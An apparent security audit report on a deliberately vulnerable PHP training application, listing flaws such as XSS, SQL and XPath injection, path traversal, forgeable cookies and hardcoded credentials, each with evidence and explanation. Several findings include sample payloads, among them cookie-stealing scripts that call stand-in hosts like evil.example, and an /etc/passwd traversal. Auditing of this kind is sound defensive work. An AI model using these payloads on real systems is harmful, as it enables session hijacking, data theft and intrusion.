
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped `$_POST` values interpolated into HTML
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$resource = $_POST['resource'];
...
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: Both `$_POST['user']` and `$_POST['resource']` are reflected directly into the lesson's HTML output (`$this->htmlContent`) without any HTML-encoding (e.g., `htmlspecialchars`). An attacker can craft a POST request (or a link/form that triggers it) with e.g. `resource=<script>document.location='https://evil.tld/?c='+document.cookie</script>` or `user=<img src=x onerror=alert(document.cookie)>`. When the victim views the lesson page, the injected script executes in the context of the application origin, enabling session/cookie theft, request forgery on behalf of the victim, and defacement. The value is also stored into `$this->htmlContent` for the remainder of the render, so it is a straightforward reflected XSS sink.

### [MEDIUM] Broken access control: authorization decision based on attacker-controlled user identity
- **File**: `challenges/single/AccessControlMatrix/index.php:68`
- **CWE**: CWE-639
- **Evidence**:
```php
if (isset($_POST['user'])) {
    $userId = $this->getUserId($_POST['user']);
    $resource = $_POST['resource'];
    $userRole = \jf::$RBAC->Users->AllRoles($userId);
    ...
    if (\jf::Check($resource, $userId)) {
```
- **Explanation**: The identity used for the authorization check (`\jf::Check($resource, $userId)`) is taken verbatim from the client-supplied `user` POST parameter and resolved to a user ID, instead of being derived from the authenticated session. Any caller can enumerate arbitrary usernames (e.g., `John`, `Shivam`, `Larry`, `Mark`) and resources, and the server will perform the permission check — and reveal the "Access Granted/Denied" result — for that chosen identity. This allows privilege probing/impersonation of other users (an attacker can determine which resources any other user can access) and lets an unauthorized caller satisfy the lesson's completion condition at line 79–81 by simply posting `user=Larry` with `resource=account_manager`. This is the classic flaw the lesson demonstrates, but as implemented the endpoint trusts a client-controlled identity for an authorization decision, which is a concrete broken-access-control weakness.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken access control: Delete action performs no authentication or role check
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only server-side guard before `deleteUser()` is a self-deletion check against the session value. There is no verification that the caller is logged in and no verification that the caller has the `admin` role — the role is fetched only to mark the lesson complete. Since `$loggedUser` is `null` for an unauthenticated request, the self-check passes and `deleteUser($_POST['user'])` executes, so anyone can send `action=Delete&user=<id>` and delete arbitrary user records. Even for logged-in users, the "Delete" privilege is enforced purely client-side by only rendering the Delete button for admins (lines 191–197); an employee can tamper the POST to delete other users, which is exactly the business-layer authorization bypass.

### [HIGH] IDOR on View action exposes any user's PII including credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` fetches and renders the full record for whatever `$_POST['user']` identifier is supplied, with no check that the requester has a session and no check that the requester's role permits viewing other users (employees are only offered their own id in the UI at lines 168–170). By tampering the `user` POST parameter, any caller — including one with no session at all — can retrieve the first/last name, street, city, phone, salary, credit card number (`cc_no`) and card limit (`cc_limit`) of every user in the table, resulting in mass disclosure of personally identifiable and financial data.

### [MEDIUM] Cleartext storage and comparison of passwords and credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-312
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
...
"CREATE TABLE ".self::TABLE_NAME. "(id int not null auto_increment primary key,
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
street varchar(100), city varchar(50), phone varchar(20), salary int, cc_no varchar(20),
cc_limit varchar(10))"
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Passwords are stored in the database in plaintext (and equal to the usernames) and authentication is performed by direct plaintext comparison instead of a password hash, so any read access to the table (e.g., via the IDOR above, a backup, or SQL logging) immediately discloses valid credentials. Full payment card numbers (`cc_no`, e.g. `4437334565679921`) are likewise stored unencrypted and rendered in HTML, violating basic data-at-rest protection expectations; a single database compromise leaks every user's credentials and card numbers.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication bypass via fail-open exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is populated with the attacker-supplied username *before* the credentials are validated (line 76). If the credential check throws an exception — e.g., by submitting the form with the `password` parameter removed entirely, so that reading `$_POST['password']` raises an "undefined index" error that the framework's error handler converts to an exception — the `catch` block swallows it and skips `deleteSessionData()`. Execution then falls through to line 99, where `getSessionData(self::SESSION_NAME)` returns the attacker's username and `showWelcomeMessage()` renders the authenticated view. An attacker therefore bypasses authentication completely by POSTing only `username=webgoat` (or any value) and `submit` without a `password` field, gaining logged-in state without ever presenting valid credentials.

### [MEDIUM] XSS via unescaped username echoed into HTML
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
<form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: `$username` originates from `$_POST['username']` (stored in the session at line 76 and retrieved at line 99) and is interpolated into the HTML response without `htmlspecialchars()` or any output encoding. An attacker submits a username such as `<img src=x onerror=alert(document.cookie)>`, which is persisted in the session store and then rendered as raw HTML on every subsequent page load for that session (stored XSS). If the lesson/session store is shared or session identifiers are predictable across users of the application, the payload can be used to execute attacker-controlled JavaScript in other users' browsers, enabling session hijacking or actions on their behalf.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid authentication credentials are hardcoded in source control. Anyone with access to the codebase (or able to guess the trivial default) can authenticate as the valid user, and the credentials cannot be rotated or revoked without a code change and redeployment.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Missing access control on admin configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The sole gate protecting the sensitive configuration page is a pattern match on the request path: if the URL ends in `/conf`, the page is rendered and marked complete. There is no authentication or authorization check whatsoever (no session validation, no role check) before `showConfig()` is invoked. Any unauthenticated user who guesses or enumerates the URL — the classic forced-browsing / direct-request attack — reaches the admin configuration page ("You can reset the admin password"), enabling unauthorized modification of admin credentials and full account takeover. Security here depends only on the URL being secret, which is not an access control; the check must be replaced with a server-side session/permission verification. (Note also that `$_REQUEST['__r']` is read without an `isset()` guard, and `$_REQUEST` merges GET/POST/COOKIE sources, allowing the routing value to be supplied via cookie.)

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The credentials for the `admin` account are stored as plaintext constants in the source code. Anyone with read access to the source (this is a publicly distributed codebase) learns the administrative password `!sj@LHU88&2G` without any authentication. Hardcoded secrets cannot be rotated without a code change, and they also document the exact credential an attacker needs for the account referenced by the recovery flow below.

### [MEDIUM] Weak password recovery mechanism: guessable secret, no lockout, plaintext password disclosure
- **File**: `challenges/single/ForgotPassword/index.php:71-82`
- **CWE**: CWE-640
- **Evidence**:
```
        if (isset($_POST['submit'])) {

            if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                // If the submission is correct
                $this->setCompleted(true);

                //Remove the form
                $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));

                //Show the password
                $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The "forgot password" flow authenticates the user with a single low-entropy security question ("favorite color") that has a tiny keyspace of common color names. There is no rate limiting, lockout, CAPTCHA, or any other anti-automation control on repeated attempts (the lesson hints themselves confirm: "There is no lock out policy in place, brute force your way!"). An attacker can enumerate a username (e.g., `admin`) and brute-force the color in a handful of scripted requests; upon success the application discloses the actual account password in the HTTP response. Because the real password can be echoed back, it also implies credentials are stored/derivable in plaintext rather than hashed. Impact: full account takeover via the recovery channel.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HttpOnly and Secure flags
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
...
setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
- **Explanation**: The cookie `unique2u`, carrying a session-style token (`SESSION-123456678`), is set with the `httponly` parameter explicitly `false` (line 60) and the `secure` parameter unset (`null` → `false`) on both code paths — including the "httpOnly enabled" branch at line 76. Consequences: any XSS on the page can read the cookie via `document.cookie` and exfiltrate it (session hijacking / credential theft if a real session value were used), and because the `Secure` flag is never set, the browser will also transmit the cookie over cleartext HTTP where a network attacker (rogue Wi-Fi, MITM) can capture it. In this specific lesson the value is a hardcoded fake token, so direct impact is limited, but the cookie-handling configuration itself is insecure and would be a session-hijacking vector if applied to a real session identifier.

## challenges/single/HiddenFields/index.php

### [HIGH] Server trusts client-controlled hidden field for price calculation
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
```
- **Explanation**: The application computes the amount charged to the user's credit card using the `price` value submitted via a hidden form field. Hidden fields are fully attacker-controlled: an attacker only needs to intercept the POST request (e.g., with a browser proxy or `curl`) and change `price` to any value, such as `1`, to have the server charge an arbitrary amount instead of the legitimate catalog price. The server performs no validation of the price against a server-side value, so the financial transaction logic can be bypassed entirely, resulting in price manipulation/financial loss. (The lesson completion check at line 68 confirms the server makes its decision based solely on this tamperable input.)

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The raw `$_POST['username']` value is URL-decoded and then concatenated directly into `$this->htmlContent`, which is rendered in the victim's browser, without any HTML encoding (e.g., `htmlspecialchars`) or output filtering. The `str_replace("\n", "<br>", ...)` on line 71 only affects submissions containing a newline and performs no sanitization of HTML metacharacters; the unescaped concatenation on line 73 executes for *every* submission. An attacker can submit `username=<script>document.location='https://evil.example/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` payload) and trick a victim into triggering the POST; the injected JavaScript then executes in the context of the application's origin, enabling session cookie theft, credential harvesting via a fake login form, or actions performed on behalf of the victim.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
    106              $queryResults = $this->getWeatherInfo($_POST['station']);
...
    147              return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The attacker-controlled `$_POST['station']` value is passed unvalidated and unparameterized into `getWeatherInfo()`, where it is concatenated directly into the SQL statement. Since the injection point is numeric (no quotes), an attacker can trivially inject arbitrary SQL, e.g. `station=101 OR 1=1` to dump all rows, or use `UNION SELECT` payloads to read data from any other table in the database (users, sessions, etc., depending on the privileges of the `\jf::SQL` DB account). The application even reflects the constructed query back to the user (line 89), making error/union-based exploitation easier. The impact is unauthorized access to and disclosure of the entire database content reachable by the application's DB user.

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
    88              $this->htmlContent .= "<div class='alert alert-warning'>
    89                  SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated into the HTML response without any output encoding (`htmlspecialchars`) or input validation. An attacker can craft a page containing an auto-submitting form that POSTs a payload such as `<img src=x onerror=alert(document.cookie)>` or `<script>...</script>` as `station`; when a victim submits the form, the script executes in the context of the application origin, allowing cookie/session theft, credential harvesting, or actions performed as the victim (e.g., lesson state manipulation). Because the same value is also injected into SQL, the XSS and SQLi can be combined in a single request.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory with no validation, canonicalization, or allow-list (no `basename()`, `realpath()` prefix check, or rejection of `..` sequences). An attacker simply POSTs `file=../../../../etc/passwd` (or `../../<any application file>`) to escape the intended directory; `file_get_contents()` then returns the file's contents, which are rendered back into the page. This lets an unauthenticated attacker read any file readable by the PHP process: `/etc/passwd`, application configuration files containing credentials, `.env` files, private keys, session files, or the source code of other virtual hosts — potentially leading to full server compromise.

### [LOW] Reflected XSS via unescaped `file` parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw, attacker-controlled `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()`/output encoding. A payload such as `<img src=x onerror=alert(document.cookie)>` submitted as `file` is reflected verbatim into the page. Exploitation is constrained because the reflection only occurs after `file_exists($filePath)` succeeds, so the attacker needs a path containing markup that exists on disk (e.g., a file or directory name previously planted via an upload feature on the same host); otherwise the injection is limited to the traversal payload itself. Where achievable, it allows script execution in the victim's browser session (cookie theft, session hijacking, defacement of the lesson page).

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content rendered in Stage 2
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The attacker-controlled `$_POST['content']` is stored in the session (line 79) and later appended verbatim to the HTML page output in `showStage2()` (line 148) with no `htmlspecialchars()`/output encoding. The only validation is `strpos($_POST['content'], "?SID=")`, which is trivially satisfied while still allowing arbitrary markup, e.g. `?SID=x<script>document.location='//evil/?c='+document.cookie</script>`. Because the value persists in the session, the payload executes every time the victim reaches Stage 2; combined with a CSRF auto-submit form (the stage-1 POST handler has no CSRF token or level check), an attacker can plant the payload into a victim's session and hijack their session/cookies.

### [MEDIUM] Reflected HTML/XSS injection via Host header in URL rewriting
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

$this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is derived from the user-supplied `Host:` request header and is interpolated unescaped into an HTML attribute. A request with `Host: example.com/'><img src=x onerror=alert(document.cookie)>` (accepted by default PHP/Apache configurations without strict host validation) breaks out of the `href='...'` attribute in the Stage 1 page, yielding attacker-controlled HTML/JavaScript execution in the victim's browser. `$_SERVER['REQUEST_URI']` is likewise reflected raw, so a crafted URI containing quotes (e.g. `/?x='><script>…</script>`) achieves the same injection without relying on the Host header.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The login check at line 89 (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`) validates against plaintext credentials hardcoded in the source. Anyone with access to the codebase (or the published repository) obtains valid login credentials, and the credentials cannot be rotated without a code change. This is a concrete hardcoded-secret weakness, though impact is limited in this training context.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie (trivially reversible token, no keyed integrity)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-327
- **Evidence**:
```
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
    $this->showWelcomeMessage(self::USERNAME1);
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The cookie is the *only* authentication check, and its value is fully derivable from the username: it is just `username . "12345"` passed through a Caesar shift (+1 per character) and a string reversal — no secret key, MAC, or randomness. Anyone who knows a username (or reads this source) can compute a valid token offline and forge the cookie without ever authenticating. E.g. for `alice`, `encode("alice12345")` = `"bmjdf23456"` reversed = `65432fdjmb`; sending `Cookie: AuthCookie=65432fdjmb` grants access as `alice` (lines 95–98) with no password, completely bypassing authentication and allowing impersonation of any account.

### [MEDIUM] Hardcoded credentials and hardcoded cookie salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames and passwords are hardcoded in source (with username == password, e.g. `webgoat`/`webgoat` at lines 71–76), so anyone with access to the codebase or the ability to guess trivial pairs obtains working login credentials. The token "salt" `12345` is likewise hardcoded and combined with the predictable `encode()` scheme (lines 72, 75, 91–95), meaning the cookie-generation secret is public, enabling offline forgery of auth cookies for every account, including `alice` which has no login path at all.

### [LOW] Authentication cookie set without HttpOnly/Secure attributes
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The session-bearing `AuthCookie` is emitted with default flags only. Without `HttpOnly`, any injected script can read the cookie and exfiltrate it (allowing the cookie-forgery/replay bypass to be performed from another browser); without `Secure`, the value is also sent over plaintext HTTP and can be sniffed. Combined with the predictable token value, interception yields immediate account impersonation.

### [LOW] Missing CSRF protection on login and logout actions
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:83`
- **CWE**: CWE-352
- **Evidence**:
```
// If logout is clicked
if (isset($_POST['logout'])) {
    setcookie(self::AUTH_COOKIE, "", time() - 3600);
    unset($_COOKIE[self::AUTH_COOKIE]);
}
```
- **Explanation**: Neither the login handler (lines 70–80) nor the logout handler verifies any per-session CSRF token, and the generated logout form (line 120) contains none. An attacker can craft an auto-submitting cross-site form that silently logs the victim out (session-termination DoS), or performs login CSRF by posting `username=webgoat&password=webgoat`, forcing the victim's browser into an authenticated state under attacker-chosen credentials.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in employee login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The user-supplied `$_POST['username']` and `$_POST['pass']` values are interpolated directly into the XPath expression without any sanitization, escaping, or use of parameterized queries (e.g., `xpath` with variable bindings). An attacker can break out of the string literal and alter the query logic. For example, submitting `username = ' or '1'='1` (with any password, or `passwd = ' or '1'='1`) transforms the predicate into `[loginID='' or '1'='1' and passwd='...']`, which matches every `<employee>` node. This constitutes a complete authentication bypass: the attacker is treated as successfully logged in and, since the matched node list contains more than one entry (the code's own success condition at line 76), the lesson is marked complete. The loop at lines 81–88 then renders the matched records, disclosing the `loginID`, `accountno`, and `salary` of all employees in the XML document. More advanced payloads using XPath functions (e.g., `string-length()`, `substring()`, `count()`) allow blind extraction of arbitrary node values from the XML file.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped user input in error message
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is reflected back into the HTML response without any output encoding (no `htmlspecialchars()` or equivalent). The `is_numeric()` check does not prevent this — it actually guarantees exploitation: any payload that is not a number (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>` or `<img src=x onerror=alert(document.cookie)>`) fails the check and is routed into the error branch, where it is concatenated directly into `$this->htmlContent` and rendered by the victim's browser. An attacker can craft a malicious link or form that submits this POST parameter to a logged-in victim, executing arbitrary JavaScript in the context of the application's origin. The lesson's own hints confirm the impact is real: the injected script can disclose the session cookie (`JSESSIONID`) or interact with sensitive page content such as the credit card form, enabling session hijacking and credential/payment-data theft.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unsanitized user-supplied message
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
```php
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
```php
private function addMessage($message)
{
    \jf::SQL("INSERT INTO ".self::TABLE_NAME."(message) VALUES (?)", $message);
}
```
- **Explanation**: The attacker-controlled `$_POST['message']` is persisted to the database with no sanitization or output encoding, and is later interpolated directly into the HTML response (`"<li>$message[message]</li>"`). An attacker submits a payload such as `<script>fetch('http://evil.example/?c='+document.cookie)</script>` as a message; the payload is stored and then executed in the browser of every user who loads this lesson page, enabling session-cookie theft, arbitrary actions on behalf of victims, and defacement. Because the payload is stored server-side, the attack persists across requests and sessions and affects all visitors until the messages table is cleared. (This is the flaw the lesson is designed to demonstrate, but in the deployed application it is a genuine, exploitable stored XSS affecting every user of the platform.)

_No other vulnerabilities found._ (The SQL statements use a constant table name and a parameterized placeholder, so the SQL usage shown is not injectable.)

## challenges/single/XSS3/index.php

### [HIGH] Stored/DOM XSS via unsanitized user-supplied message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is passed to `addMessage()` with no validation, escaping, or output encoding, and per the lesson design (the hints on lines 57–58 confirm the message is rendered into the already-loaded page's DOM) it is later inserted into the HTML by the lesson's JavaScript. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` or `<svg onload=fetch('//evil/?c='+document.cookie)>`, which executes in the browser of every user who views the message (stored XSS). This allows cookie/session theft, credential capture via injected forms, keylogging, and arbitrary actions performed in the victim's authenticated session on the application.

### [LOW] Server trusts client-supplied `success` flag to mark lesson complete
- **File**: `challenges/single/XSS3/index.php:65-67`
- **CWE**: CWE-807
- **Evidence**:
```
if (isset($_POST['success'])) {     // If the submission is correct
    $this->setCompleted(true);
}
```
- **Explanation**: Correctness of the solution is never verified server-side; the server unconditionally marks the lesson as completed whenever the client sends a `success` parameter. Any user can bypass the challenge entirely by sending `POST ...&success=1` (e.g., with `curl`), tampering with completion/progress state without solving the lesson. Impact is limited in a training platform, but it is a concrete reliance-on-untrusted-input flaw: any security or authorization decision (here, challenge completion) is made based on attacker-controlled data.
